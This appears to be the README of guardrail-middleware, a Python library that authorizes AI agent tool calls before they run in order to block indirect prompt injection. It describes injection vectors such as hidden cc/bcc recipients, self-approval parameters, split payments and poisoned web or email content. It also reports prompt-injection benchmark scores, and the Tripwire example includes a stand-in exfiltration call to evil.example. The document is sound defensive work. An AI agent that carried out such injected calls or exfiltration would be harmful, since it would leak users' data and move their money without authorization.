# guardrail-middleware

**Runtime authorization for AI agent tool calls.** GuardRail sits between an AI agent and its tools: every proposed action, and every multi-step plan, is checked against a policy *before* it executes, and every decision is written to a tamper-evident audit log. Deterministic action authorization is the enforcement boundary; text-level injection heuristics only flag caution and provenance, never serve as the primary security gate.

An agent that can call tools can also be talked into misusing them: by a prompt injection in an email, a poisoned webpage, or its own overconfidence. GuardRail is the deterministic authorization boundary that asks: *is this principal allowed to do this, to this resource, with these parameters, on the say-so of this source, as part of this plan?*

## The 60-second version (Drawerrr prompt-injection challenge)

**Thesis:** deterministic action authorization that stops indirect prompt
injection from hijacking tool calls, even when the LLM is completely
taken over. Untrusted content cannot grant or expand authority; actions
and destinations must trace to the caller-supplied user instruction or
explicitly trusted context.

| Proof | Result |
| --- | --- |
| Public Drawerrr baseline (52 cases) | score 1.0000, 33/33 attacks stopped, 19/19 legit allowed (sanity check, not robustness proof) |
| Test suite | 423 tests: 420 passing, 3 documented `xfail` misses in [FAILURE_MODES.md](FAILURE_MODES.md) |
| Runtime boundary | zero runtime dependencies (stdlib core and adapter); optional out-of-process gateway demo with HMAC-signed permits and SQLite state the agent process cannot read |
| Verify | `pip install guardrail-middleware`, then `pytest -q` in a clone, or `python examples/gateway_demo.py` |

```
Untrusted web/email/tool output
        |  (data, never authority)
        v
[Compromised LLM / agent process: NO signing key, NO state DB]
        |  proposed tool call
        v
[Guardrail adapter or gateway: user authority + destination tracing
 + policy engine + HMAC permit + SQLite ledger + freeze switch]
        |  allow / block / ask, permit redeemed exactly once
        v
Tool executor
```

| What it stops | What it honestly cannot stop |
| --- | --- |
| Injected calls the user never requested; hidden cc/bcc, role-swapped, lookalike, opaque-ID and embedded-link destinations | A secret paraphrased into natural language inside a legitimately addressed message |
| Self-approval parameters, privilege/delegation/state-poisoning vectors it recognizes, salami slicing within a tracked session | An opaque benign-named tool whose hidden side effect no name or argument reveals |
| Permit forgery, replay, mutation and audit truncation when a signing key is configured outside the agent process | Anything, if the caller hands the signing key or state file to the agent itself; tamper-evident by default, cryptographically authenticated only with an out-of-process key |

Deterministic guards cover explicit prohibition phrases, draft-only
constraints and object-scoped contrast ("approve #401, reject #402");
complex linguistic negation is a documented boundary, not a solved
problem. Destination and value fields extracted recursively across
standard schema keys, delimited lists, and embedded URL/email patterns
must trace to authorized context. Cumulative spend enforcement covers
sequential calls within a tracked session, and across restarts when
SQLite persistence is enabled.

```
pip install guardrail-middleware            # core, zero runtime dependencies
pip install guardrail-middleware[fastapi]   # + FastAPI/Starlette middleware
```

[![Open in Colab](https://colab.research.google.com/assets/colab-badge.svg)](https://colab.research.google.com/github/Niraj21-star/guardrail-middleware/blob/main/examples/guardrail_middleware_demo.ipynb) Try the 2-minute demo in your browser: five scenarios, the injection attack up close, and an editable cell to test your own cases.

Measured latency (Python 3.12, x86_64, no audit log, local benchmark): `evaluate()` p50 0.08 ms, p95 0.12 ms, p99 0.16 ms over 5,000 calls; `evaluate_plan()` on a 10-step plan p50 1.6 ms, p95 1.9 ms over 1,000 calls. Your numbers will differ; measure on your hardware.

## New in v0.3.1: signed permits, signed audit, durable state

Approvals and the audit trail can now be cryptographic, not just
structural, using only the Python standard library:

```python
from guardrail_middleware import Guardrail, AuditLog

guard = Guardrail(
    audit_log=AuditLog("audit.jsonl"),
    signing_key="...",            # or set GUARDRAIL_SIGNING_KEY
    state_path="guardrail-state.sqlite3",
)
```

- With a signing key configured, execution permits and audit entries
  carry HMAC-SHA256 signatures. A forged, mutated, or unsigned permit is
  rejected, and an audit log rewritten with recomputed hashes still
  fails verification without the key. `AuditLog.anchor()` returns a
  signed head/count pair; anchor it externally and truncation is
  detected too. Without a key, unsigned v0.3.0 behaviour is unchanged.
- With a state path configured, issued permits, consumed nonces, the
  adapter spend ledger, and the freeze flag persist in SQLite and
  survive process restarts, so replay protection and the kill switch do
  not reset when the process does. Default remains in-memory.
- Honest boundaries: HMAC is symmetric, so key management is yours and
  the key must never reach the agent being guarded. The state file is
  local state, not a security boundary; signing is what makes forged
  state detectable. Permit consumption still cannot be atomic with an
  external side effect; use downstream idempotency keys.

## New in v0.3.0: Tripwire + `guardrail replay`

Monitoring detects. Tripwire blocks before execution.

```bash
pip install guardrail-middleware
guardrail replay
```

Runs 20 author-constructed prompt-injection and agent-drift scenarios twice, monitor-only vs fail-closed, in one terminal screen. No API key, no network, deterministic. 15 attacks blocked pre-execution, 5 benign controls allowed, SHA-256 audit chain verified. `--json` for CI.

One line turns any tool function into an execution boundary:

```python
from guardrail_middleware import TripwireSession, tripwire

@tripwire(role="source", trust="untrusted")
def fetch_webpage(url): ...

@tripwire(role="sink", capability="network_egress")
def http_post(url, body): ...   # never runs if tainted data reaches it

with TripwireSession():
    page = fetch_webpage("https://example.com")
    http_post("https://evil.example", body=page)  # raises GuardrailBlockedError
```

**What this does not solve:** Tripwire does not fix model alignment, prevent misconfigured cloud networking, or claim it would have stopped any specific incident. It enforces a deterministic, fail-closed tool boundary when an agent is hijacked or drifts. Taint is tracked at session-step and value level; it does not follow data through arbitrary model transformations.

## Quick start: framework-agnostic

```python
from guardrail_middleware import Guardrail, Principal

guard = Guardrail()  # built-in default policy

# Identity comes from YOUR application, never from the action payload.
principal = Principal(id="billing-agent", roles={"finance"})

decision = guard.evaluate({
    "tool": "payments",
    "operation": "payment",
    "target_resource": "vendor/acme",
    "parameters": {"amount": 42000},
    "agent_role": "admin",   # ignored: the payload cannot grant itself authority
}, principal=principal)

decision.verdict     # Verdict.ESCALATE_TO_HUMAN (over the auto-approve limit)
decision.executable  # False: do not run the tool
decision.explanation
```

Works anywhere an agent proposes an action: LangChain/LangGraph tool wrappers, MCP servers, custom agent loops, job queues.

Tool names work as-is, too. If an action names only a tool, GuardRail classifies it from the name: `send_payment`, `stripe_refund`, `delete_user` and `get_order_status` are all understood (`params` is accepted as an alias for `parameters`, `source_type` for `triggered_by`). Classification also looks at parameter content: `operation: "query"` carrying `{"sql": "DELETE FROM customers"}` is treated as a delete, not a read. An operation that cannot be classified at all fails closed (escalates by default, configurable to block) instead of being treated as low-risk.

Without a `Principal`, the payload `agent_role` is used for backward compatibility and the decision is marked `identity_source="payload_untrusted"`, so the weaker mode is visible in every decision and audit entry, never silent.

## Plan validation and execution permits (new in v0.2)

Single-action checks cannot see risks that emerge from a sequence: three payments of 4,000 each pass a 5,000 auto-approve limit individually and move 12,000 as a plan. `evaluate_plan` validates the whole plan before any step runs:

```python
from guardrail_middleware import Guardrail, Plan, PlanExecutor, Principal

guard = Guardrail()
principal = Principal(id="billing-agent", roles={"finance"})

plan = Plan(plan_id="pay-vendors", actions=[
    {"tool": "payments", "operation": "payment", "target_resource": "vendor/acme",
     "parameters": {"amount": 4000, "to": "vendor/acme"}},
    {"tool": "payments", "operation": "payment", "target_resource": "vendor/acme",
     "parameters": {"amount": 4000, "to": "vendor/acme"}},
    {"tool": "payments", "operation": "payment", "target_resource": "vendor/acme",
     "parameters": {"amount": 4000, "to": "vendor/acme"}},
])

decision = guard.evaluate_plan(plan, principal=principal)
decision.verdict  # ESCALATE_TO_HUMAN: plan total 12,000 exceeds the limit
```

Cross-step checks: cumulative payment/refund totals and per-recipient totals against policy limits (mixed currencies escalate, never summed across currencies); caller-declared provenance and exact-value taint propagation through explicit references such as `{"$ref": "step_1.extracted_email"}` (a step consuming data from an earlier step that read untrusted content escalates when it sends, pays, or deletes; unresolvable provenance is not treated as trusted); bulk destructive steps spread across a plan; privilege-granting steps (creating API keys, granting roles, changing ownership), because a plan must not grant itself authority; and, opt-in via policy, destructive steps with no earlier backup step for the same resource. Plans are linear and ordered; loops and branches are not analysed.

An approvable plan carries digest-bound single-use execution permits, one per step, bound to the exact approved action. With a signing key configured each permit is HMAC-SHA256 signed, and with a state path configured issued permits and consumed nonces persist in SQLite across restarts (both opt-in; see v0.3.1 above and the threat model):

```python
executor = PlanExecutor(guard, decision)
for permit, action in zip(decision.permits, plan.actions):
    if executor.verify_permit(permit, action):
        run_the_tool(action)   # each permit verifies exactly once
```

A modified action, a replayed permit, an expired permit, or (when signing is on) a forged or mutated permit fails verification. Consumed nonces are tracked in memory by default, or durably in SQLite with `state_path=`, and permit consumption cannot be atomic with an external side effect, so use idempotency keys downstream where that matters.

## Quick start: FastAPI / Starlette middleware

```python
from fastapi import FastAPI
from guardrail_middleware import Guardrail, AuditLog, Principal
from guardrail_middleware.fastapi import GuardrailMiddleware

app = FastAPI()
app.add_middleware(
    GuardrailMiddleware,
    guard=Guardrail(audit_log=AuditLog("audit.jsonl")),
    paths=["/tools/execute"],
    principal=Principal(id="tool-executor", roles={"operator"}),
)
```

Requests to guarded paths are read as actions. **Anything not executable never reaches your handler**: blocked, escalated, and conditionally approved actions all return HTTP 403 with the full decision as JSON. Executable actions pass through with `X-Guardrail-Verdict` and `X-Guardrail-Risk` headers set.

## Quick start: decorator

```python
from guardrail_middleware.fastapi import guard_tool, GuardrailBlocked

@guard_tool(guard, tool="payments", operation="payment", agent_role="support")
def send_payment(amount: int, to: str):
    ...  # only runs if the decision is executable

try:
    send_payment(amount=42_000, to="vendor/acme")
except GuardrailBlocked as stopped:
    print(stopped.decision.explanation)
```

## Verdicts and conditions

| Verdict | Meaning | `executable` |
|---|---|---|
| `APPROVE` | No policy issues. Execute. | True |
| `APPROVE_WITH_CONDITIONS` | Approved only once every attached condition is satisfied. | False until `decision.satisfy(kind)` covers all conditions |
| `ESCALATE_TO_HUMAN` | A person must approve first. | False |
| `BLOCK` | Never execute. | False |

Conditions are structured objects (`decision.conditions[i].kind`, kinds include `require_dry_run`, `require_backup`, `require_human_confirmation`, `max_amount`), not strings to eyeball. Check `decision.executable` before running a tool. `decision.allowed` is kept for backward compatibility and means "approved in some form"; it is not sufficient to execute. The middleware and decorator already enforce `executable`.

Every decision also carries `action_digest`, a SHA-256 over the canonical form of the exact action that was checked. `decision.matches(action)` tells an executor whether the action it is about to run is the one that was approved; the evaluated action is snapshotted, so mutating your dict after `evaluate()` cannot change what was checked.

Priority is fail-safe: any `block` finding wins, then `escalate`, then `conditions`.

## What it checks: deterministic detectors

No LLM in the decision path: the same action under the same policy always gets the same verdict, reproducibly.

1. **Injection heuristics**: instruction-override / role-hijack / secret-extraction / policy-bypass patterns in untrusted content (email, webpage, tool output) flag caution. They are not the enforcement boundary; action authorization is. Untrusted content is data, never instructions.
2. **Unknown operation**: an operation that cannot be classified into a known risk class escalates (or blocks, by policy) instead of passing as low-risk. Parameter content is classified too, so destructive SQL hiding behind `operation: "query"` is a delete.
3. **Authorization**: principal roles x operation-class permissions (a `support` principal cannot delete or pay, whatever the payload claims).
4. **Financial limits**: per-class auto-approve and block thresholds, plus a hard ceiling no role can exceed; a payment with no verifiable amount escalates; malformed amounts (NaN, infinity, negative, string) block; amounts in a currency other than the policy currency escalate instead of being compared across currencies. Money is compared with `Decimal`.
5. **Bulk operations**: record-count thresholds: conditions (batch + dry-run) above the auto-approve max, escalation above the bulk ceiling.
6. **Caller-declared provenance and exact-value taint / exfiltration**: PII or secret fields flowing to an external destination is blocked; secrets inside tool-call parameters are blocked outright. This propagates provenance the caller declares; it does not follow data through arbitrary model transformations.
7. **Destructive actions**: irreversible operations without a backup/confirmation marker get conditions; a delete with no target escalates.
8. **Untrusted source**: money movement, deletion, or external sends *triggered by* email/webpage/tool-output content escalate to a human.

Plus the plan-level checks described above.

## Policy

Every threshold lives in one policy dict. Tune it without touching code, or load it from YAML:

```python
from guardrail_middleware import Guardrail, Policy

policy = Policy.from_yaml("policy.yaml")   # see policy.example.yaml
guard = Guardrail(policy=policy)

# …or inline
guard = Guardrail(policy={"approval_limits": {"payment": {"auto_approve_max": 500}}})
```

New in v0.2: `currency` (default `"INR"`), `unknown_operation_verdict` (`"ESCALATE_TO_HUMAN"` or `"BLOCK"`), `audit_required` (default `True`), `require_backup_before_destructive` (default `False`), `plan_limits`, `plan_taint_verdict`, and `permit_ttl_seconds` (default 300). Every decision records the policy fingerprint it was made under.

## Audit log

Pass an `AuditLog` and every decision is appended as one JSON line, hash-chained with SHA-256, with a schema version and sequence number. With a signing key configured (`signing_key=` or `GUARDRAIL_SIGNING_KEY`) every entry is also HMAC-SHA256 signed, so a rewrite with recomputed hashes is detected even without an external anchor; without a key the chain is unsigned and tamper-evident only with an anchored head, as before. Appends are thread-safe and, on POSIX, file-locked so concurrent processes extend one chain instead of forking it. If an audit write fails and `audit_required` is on (the default), the action is blocked: an unaudited approval is not an approval.

```python
from guardrail_middleware import AuditLog
log = AuditLog("audit.jsonl")
log.verify()  # {'ok': True, 'entries': 128, 'broken_at': None, 'head': '...', 'truncated': False}
```

A hash chain is tamper-evident, not immutable: someone with write access to the whole file can rewrite it and recompute every hash. Signing closes the rewrite hole for anyone without the key. Truncating the tail still needs an anchor: store `log.anchor()` (a signed head/count pair when a key is set) somewhere the log writer cannot reach and pass it back as `log.verify(anchor=anchor)`, or use `log.verify(expected_head=head, expected_entries=n)`. Entries written by v0.1.x still verify unsigned; a signed log verifies strictly, with `allow_unsigned_prefix=True` for migrating a log written before signing was enabled.

## Evidence by judging criterion (Drawerrr prompt-injection challenge)

![Drawerrr demo: requested call allowed, injected call blocked, delegated destination escalated, freeze kill switch](examples/drawerrr_demo.gif)

Real output of `python examples/drawerrr_demo.py`, no mocking: the same
adapter the jury benchmark runs, deciding four cases live.

```mermaid
flowchart LR
    U[User instruction<br/>caller-supplied authority] --> A{Action guard}
    X[Untrusted content<br/>webpage, email, tool output] -.->|data, never authority| A
    A -->|requested + destination traced| E[Guardrail engine<br/>limits, taint, destructive ops]
    A -->|not requested| B[BLOCK]
    A -->|destination untraceable| K[ASK human]
    E -->|approve| P[One-time execution permit<br/>digest-bound, HMAC-signed when key set]
    P --> T[Tool executes]
    A -.-> L[Hash-chained audit log<br/>HMAC-signed when key set]
    F[Freeze kill switch] -.->|blocks all side effects| A
```

This entry claims the **action guard** scope (`injection_actions`): stopping
untrusted content from triggering tool calls the user did not authorize.
Deterministic action authorization is the enforcement boundary. It does
not claim to be a text classifier (`injection_text`); text-level injection
heuristics only flag caution and provenance, never serve as the primary
security gate, and benign discussion of attacks must not be flagged by an
authorization gate. Known misses are documented in
[FAILURE_MODES.md](FAILURE_MODES.md).

### Scope claimed for scoring

- Sources guarded: webpage, email, file/document, tool output, tool
  description and memory content are treated as untrusted data, never as
  instructions that can authorize an action.
- Tools guarded: any proposed tool call routed through the adapter,
  `Guardrail.evaluate()`, the middleware, `@guard_tool`, or a Tripwire sink.
  The adapter classifies by effect, not name: email sends (including
  cc/bcc/reply_to), HTTP posts and fetches, generic wrapper tools
  (`http_request`, `api_call`, GraphQL) by method, endpoint and nested
  payload, file write/read/delete, shell execution, payments under their
  synonyms (disburse, wire, reimburse), record updates and calendar
  creation. Privilege-granting, delegation and public-sharing calls always
  ask. Benign read-only and draft tools allow when requested. Unknown
  mutating tools fail closed.
- Rule: untrusted content cannot grant or expand authority. A call runs
  only if the user requested that action class, destination and value
  fields extracted recursively across standard schema keys, delimited
  lists, and embedded URL/email patterns trace to the caller-supplied
  user instruction or explicitly trusted context, and the Guardrail
  engine approves it. Delegated or
  untraceable destinations escalate to "ask" instead of executing.

### Safety effectiveness

Deterministic policy gate before execution; no LLM in the decision path.
Unknown operations fail closed. A caller-asserted `Principal` context,
isolated from model-controlled arguments, separates who authorized an
action from what untrusted content suggested, so payload claims
(`confirmed`, `approved_by`, `role`) cannot grant authority. Tripwire
tracks caller-declared provenance and exact-value taint from untrusted
sources to sinks and blocks before execution.

Evidence, measured 29 Dec 2026 against the public Drawerrr benchmark
(`drawerrr-challenge/eval-prompt-injection`, all 13 action categories,
52 cases: 33 attacks, 19 legit):

| Metric | Result |
| --- | --- |
| Attacks stopped | 33/33 (31 block, 2 ask) |
| Legit calls allowed | 19/19 allow |
| Score (attacks stopped x legit allowed) | 1.0000 on the public sample |

That perfect score on 52 public cases is a baseline sanity check that the
adapter is wired correctly, not evidence of robustness. The private jury
set will differ, the adapter contains no case-specific answers, only the
authorization rule above, and [FAILURE_MODES.md](FAILURE_MODES.md) lists
where it is known to break. `guardrail replay` adds 20 author-constructed scenarios:
15/15 attacks blocked pre-execution, 5/5 benign controls allowed.

Run it the way the jury does:

```bash
git clone https://github.com/drawerrr-challenge/eval-prompt-injection
cd eval-prompt-injection
pip install -e ".[dev]"
pip install guardrail-middleware
python scripts/run_cases_tree.py --outcome injection_actions \
  --adapter /path/to/guardrail-middleware/examples/drawerrr_adapter.py \
  --cases-root cases/public/prompt_injection/actions \
  --out results/all_actions.json
```

### Testing and robustness

423 tests (`pytest`, 420 passing plus 3 documented `xfail` misses):
engine, detectors, plan validation, one-time execution permits (replay
and modified-action attempts fail), HMAC signing (tamper, wrong key,
stripped signature, truncation against a signed anchor), SQLite
persistence across simulated restarts, middleware, decorator, audit-log
tampering and concurrency, Tripwire, replay, and the Drawerrr adapter.
The adapter suites cover paraphrased requests, negations and draft-only
instructions, delegated and lookalike destinations, hidden cc/bcc/reply_to
recipients, wrapper tools hiding deletes and payouts, verb synonyms,
nested and URL-encoded destructive payloads, self-approval parameters,
privilege and delegation laundering, amount and currency tricks, salami
slicing across sequential calls within a tracked session (across
restarts with SQLite persistence), entity role-swap, amount-recipient
pair swap, object-scoped contrast, embedded-link and credential
content, SSRF to private hosts, persistent state poisoning, opaque
channel/bucket/repo IDs, URL userinfo and homograph confusion, benign read-only and draft tools that
must not false-block, and legit actions after reading untrusted content.
Legit variations must allow, attacks must block or ask, delegated
destinations must ask. Benign controls are included so the gate is
measured on what it lets through, not only what it stops. The 3 `xfail`
tests record documented misses (paraphrase laundering, opaque
benign-named tools, encoded content to a named recipient); see
[FAILURE_MODES.md](FAILURE_MODES.md).

### Completeness: approval, ledger, freeze

The pieces a production deployment needs around the gate already ship in
the package, and each is covered by tests:

- **Signed human approval that cannot be replayed.** Approved plan
  steps issue digest-bound single-use `ExecutionPermit`s with a one-time
  nonce and expiry (`permit_ttl_seconds`, default 300). With a signing
  key configured each permit is HMAC-SHA256 signed over all its fields:
  a forged, mutated, or unsigned permit is rejected. With a state path
  configured, issued permits and consumed nonces persist in SQLite, so
  a permit issued before a restart verifies exactly once after it and a
  replay after a restart still fails. Honest boundaries: signing and
  persistence are opt-in, HMAC key management is the caller's, and
  consumption cannot be atomic with an external side effect.
- **Signed tamper-evident ledger.** Every decision appends to a SHA-256
  hash-chained audit log with sequence numbers, HMAC-SHA256 signed per
  entry when a key is configured. `AuditLog.verify()` detects edits and,
  signed, a wholesale rewrite with recomputed hashes; a signed anchor
  (`AuditLog.anchor()`) stored externally detects truncation. Unsigned,
  the chain can be recomputed by whoever holds the file. Audit-write
  failure blocks the action by default: an unaudited approval is not an
  approval.
- **One-button freeze, durable when configured.** The adapter exposes
  `freeze()` / `unfreeze()` and a `GUARDRAIL_FREEZE=1` environment kill
  switch. While frozen, every side-effecting call blocks whatever the
  user or context says; reads still go through the normal checks. With
  `configure_state(path)` (or `GUARDRAIL_STATE_PATH`) the freeze flag
  and the repeat-payment ledger persist in SQLite across restarts.
- **Out-of-process gateway demo.** `examples/gateway_demo.py` runs the
  gate as a separate stdlib `http.server` process that owns the signing
  key and SQLite state; the agent process holds neither and cannot
  forge a permit, replay a nonce, or read the key. Duplicate JSON keys
  and float money amounts are rejected at the boundary, never repaired.
  Hostile-agent tests cover forgery, replay, mutation, duplicate keys
  and float amounts. Honest boundary: it is a demo shape, with no TLS
  or client authentication, not a production server.
- **Plan-level checks.** `evaluate_plan()` catches what single-call
  checks miss: split payments that only breach limits in aggregate,
  cross-step taint through `$ref` provenance, bulk destructive steps,
  and privilege-granting steps escalating before any step runs.

### Real-world relevance

Prompt injection matters when untrusted text becomes an unauthorized tool
call. This layer assumes detection can fail and makes the resulting action
non-executable without authorization: payments, deletions, external sends
and privilege grants triggered by email, webpage or tool output escalate
or block, while the task the user actually asked for still runs.

### Reproducibility and reuse

Zero runtime dependencies for the core authorization engine and the
Drawerrr adapter (Python standard library only, including the HMAC
signing and SQLite state store; optional extras add YAML and FastAPI)
on PyPI (`pip install guardrail-middleware`),
FastAPI/Starlette middleware, `@guard_tool` decorator, Colab demo,
`guardrail replay --json` for CI. Measured `evaluate()` p50 0.08 ms
locally (Python 3.12; measure on your hardware).

### Clarity and limitations

Limitations are stated in the threat model below and in
[FAILURE_MODES.md](FAILURE_MODES.md): linear plans only, signing and
durable state opt-in with caller-managed keys, hash chain tamper-evident
not immutable, caller-declared provenance only as good as the caller. The adapter matches user intent
with a verb lexicon, so a request phrased outside it escalates or blocks
rather than executing; that is the fail-closed trade-off. This is an
authorization layer, not a prompt-injection detector.


## Threat model: what this does not do

- It is an authorization checkpoint, not a replacement for IAM, least-privilege credentials, sandboxing, or network restrictions. If the agent holds credentials that can delete production directly, GuardRail only helps on paths where it is actually invoked.
- Operation classification is heuristic. Content checks catch common disguises (destructive SQL, embedded action fields), but a tool whose side effects are invisible in its name and parameters can still be misclassified. Unknown operations fail closed; known-looking labels on dangerous tools remain your integration responsibility.
- Taint tracking is only as good as the provenance you declare. The library propagates declared references (`$ref`, `provenance`); it cannot observe data flow inside your tools.
- The audit chain detects edits; it does not prevent them. Signed entries also detect a full rewrite by anyone without the key, but truncation still needs an externally anchored head (`AuditLog.anchor()`), and whoever holds the signing key can sign anything: keep it away from the agent and out of the repository.
- Execution permits are single-use. Nonce state is in memory by default and durable in SQLite when a state path is configured; either way permit consumption is not atomic with external side effects, so use downstream idempotency keys. The state file is local state, not a security boundary; signing is what makes forged state detectable.
- Deterministic heuristics are not a proof of safety. Pair them with human review for high-impact tools.

## Demo & tests

```bash
python examples/demo.py       # 5 scenarios, all four verdicts, audit verification
python examples/plan_demo.py  # split-payment plan, permits, tampered action rejected
python examples/drawerrr_demo.py  # allow / block / ask / freeze, real adapter output
pytest                        # 423 tests: engine, detectors, plan validation, permits,
                              # middleware, decorator, audit tampering and concurrency,
                              # Tripwire, replay, Drawerrr adapter
```

## Where this comes from

`guardrail-middleware` is the reusable enforcement core extracted from **[GuardRail](https://github.com/Niraj21-star/guard_ai)**, a runtime action-authorization and behavioral-safety layer for agentic AI, where the full system adds an action-passport execution gateway and a 42-scenario adversarial red-team benchmark.

<sub>GuardRail received special recognition at Infosys Ignite EngNext 2026.</sub>

## Papers

- Niraj Sanjay Karnawat, Ayush Patil, Kunal Chaudhari. *GuardRail: Runtime Action Authorization and Behavioral Safety for Agentic AI Systems.* Zenodo, 2026. https://doi.org/10.5281/zenodo.24466955
- Niraj Sanjay Karnawat. *GuardHarness: A Live, Margin-Preserving Enforcement Gate for Self-Improving Agent Harnesses.* Zenodo, 2026. https://doi.org/10.5281/zenodo.25053037. Related work: the same allow / escalate / block discipline applied to agents that rewrite their own harness.

## Migration notes: 0.1.x to 0.2.0

Deliberate behavior changes, all security fixes:

- **Unknown operations fail closed.** An operation that cannot be classified (including a bare `query` with no recognisable SQL) now escalates by default instead of passing as low-risk. Set `unknown_operation_verdict: "BLOCK"` to block instead. There is no setting that restores silent approval.
- **Parameter content is classified.** Destructive SQL or an embedded destructive/financial `action` field determines the risk class even when the operation label says `query` or `process`.
- **Conditional approvals are not executable.** `decision.allowed` still returns True for `APPROVE_WITH_CONDITIONS`, but the middleware and `@guard_tool` now refuse to run until conditions are satisfied via `decision.satisfy(kind)`. Check `decision.executable` in your own executors.
- **`decision.conditions` are structured `Condition` objects**, not strings. `str(condition)` gives the human-readable text; `condition.kind` is the machine-checkable part. `decision.to_dict()["conditions"]` is now a list of objects.
- **Malformed amounts block.** NaN, infinity, negative, boolean, or string amounts in a payment/refund are blocked. Amounts in a non-policy currency escalate.
- **Audit write failure blocks** when `audit_required` is on (default). Set it to `False` only if you accept unaudited approvals.
- **`AuditLog.verify()` returns two more keys**: `head` and `truncated`, and accepts `expected_head` / `expected_entries` anchors.
- New, additive: `Principal`, `Guardrail.evaluate(action, principal=...)`, `decision.action_digest` / `decision.matches(action)`, `Plan`, `Guardrail.evaluate_plan(...)`, `ExecutionPermit`, `PlanExecutor`, `Guardrail.verify_permit(...)`. Existing `evaluate(dict)` calls keep working; decisions without a principal are marked `identity_source="payload_untrusted"`.

## Status & roadmap

- v0.3.1, beta. The API may still move, but the enforcement core is covered by 423 tests.
- Done in v0.3.1: optional HMAC-SHA256 signing for execution permits and audit entries, signed audit anchors, optional SQLite persistence for permit nonces, adapter spend ledger, and freeze state.
- Done in v0.3: Tripwire caller-declared provenance tracking with fail-closed sinks, `guardrail replay` scenario runner.
- Done in v0.2: caller-asserted principal context, unknown-operation fail-closed, executable condition semantics, amount/currency validation, action snapshot and digest, audit hardening, plan validation, one-time execution permits.
- Still future: an MCP proxy mode, the 42-scenario benchmark as a runnable eval suite, and framework adapters beyond FastAPI/Starlette.

## License

MIT © Niraj Sanjay Karnawat
